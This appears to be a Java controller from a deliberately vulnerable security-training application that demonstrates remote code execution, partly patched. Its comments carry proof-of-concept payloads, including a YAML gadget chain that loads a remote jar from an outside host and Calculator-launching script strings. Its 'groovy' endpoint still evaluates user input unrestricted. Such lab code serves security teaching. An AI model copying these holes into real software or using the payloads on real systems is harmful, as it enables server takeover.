package org.joychou.controller;

import org.springframework.web.util.HtmlUtils;
import groovy.lang.GroovyShell;
import lombok.extern.slf4j.Slf4j;
import org.joychou.security.CommandUtil;
import org.joychou.security.SecurityUtil;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;

import javax.script.Bindings;
import javax.script.ScriptContext;
import javax.script.ScriptEngine;
import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.sql.DriverManager;


/**
 * Java code execute
 *
 * @author JoyChou @ 2018-05-24
 */
@Slf4j
@RestController
@RequestMapping("/rce")
public class Rce {

    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        String[] argv = CommandUtil.parseAllowed(cmd);
        if (argv == null) {
            return "Bad boy. I got u.";
        }

        try {
            Process p = run.exec(argv);
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }

            if (p.waitFor() != 0) {
                if (p.exitValue() == 1)
                    return "Command exec failed!!";
            }

            inBr.close();
            in.close();
        } catch (Exception e) {
            return HtmlUtils.htmlEscape(e.toString());
        }
        return HtmlUtils.htmlEscape(sb.toString());
    }


    /**
     * <a href="http://localhost:8080/rce/ProcessBuilder?cmd=whoami">POC</a>
     */
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        String[] arrCmd = CommandUtil.parseAllowed(cmd);
        if (arrCmd == null) {
            return "Bad boy. I got u.";
        }

        try {
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }
        } catch (Exception e) {
            return e.toString();
        }

        return sb.toString();
    }


    /**
     * http://localhost:8080/rce/jscmd?jsurl=http://xx.yy/zz.js
     *
     * curl http://xx.yy/zz.js
     * var a = mainOutput(); function mainOutput() { var x=java.lang.Runtime.getRuntime().exec("open -a Calculator");}
     *
     * @param jsurl js url
     */
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        if (jsurl == null || !SecurityUtil.isHttp(jsurl) || !SecurityUtil.checkSSRF(jsurl)) {
            return;
        }
        // Deny every Java class to the script so it cannot reach Runtime/ProcessBuilder, and
        // pass the url as a binding instead of concatenating it into script source.
        ScriptEngine engine = createRestrictedScriptEngine();
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        bindings.put("jsurl", jsurl);
        engine.eval("load(jsurl)", bindings);
    }

    /**
     * Builds a Nashorn engine whose ClassFilter denies every Java class. Nashorn types are
     * resolved reflectively so this class compiles on JDKs without jdk.nashorn.* (removed in
     * JDK 15). Fails closed: if the filtered engine cannot be created, no script is evaluated
     * (never falls back to an unfiltered engine).
     */
    static ScriptEngine createRestrictedScriptEngine() {
        try {
            Class<?> filterType = Class.forName("jdk.nashorn.api.scripting.ClassFilter");
            Class<?> factoryType = Class.forName("jdk.nashorn.api.scripting.NashornScriptEngineFactory");
            Object denyAll = java.lang.reflect.Proxy.newProxyInstance(
                    filterType.getClassLoader(),
                    new Class<?>[]{filterType},
                    (proxy, method, args) -> {
                        if ("exposeToScripts".equals(method.getName())) {
                            return Boolean.FALSE;
                        }
                        if ("toString".equals(method.getName())) {
                            return "DenyAllClassFilter";
                        }
                        if ("hashCode".equals(method.getName())) {
                            return System.identityHashCode(proxy);
                        }
                        if ("equals".equals(method.getName())) {
                            return proxy == args[0];
                        }
                        return null;
                    });
            Object factory = factoryType.getDeclaredConstructor().newInstance();
            Object engine = factoryType.getMethod("getScriptEngine", filterType).invoke(factory, denyAll);
            if (!(engine instanceof ScriptEngine)) {
                throw new IllegalStateException("Script engine unavailable");
            }
            return (ScriptEngine) engine;
        } catch (ReflectiveOperationException | LinkageError | RuntimeException e) {
            log.warn("Restricted script engine unavailable; refusing to evaluate script", e);
            throw new IllegalStateException("Script engine unavailable");
        }
    }


    /**
     * http://localhost:8080/rce/vuln/yarm?content=!!javax.script.ScriptEngineManager%20[!!java.net.URLClassLoader%20[[!!java.net.URL%20[%22http://test.joychou.org:8086/yaml-payload.jar%22]]]]
     * yaml-payload.jar: https://github.com/artsploit/yaml-payload
     *
     * @param content payloads
     */
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        // SafeConstructor only builds standard YAML types, so global tags such as
        // !!javax.script.ScriptEngineManager are rejected instead of instantiated.
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    @GetMapping("/sec/yarm")
    public void secYarm(String content) {
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    /**
     * http://localhost:8080/rce/groovy?content="open -a Calculator".execute()
     * @param content groovy shell
     */
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }



    public static void main(String[] args) throws Exception{
        Runtime.getRuntime().exec("touch /tmp/x");
    }
}

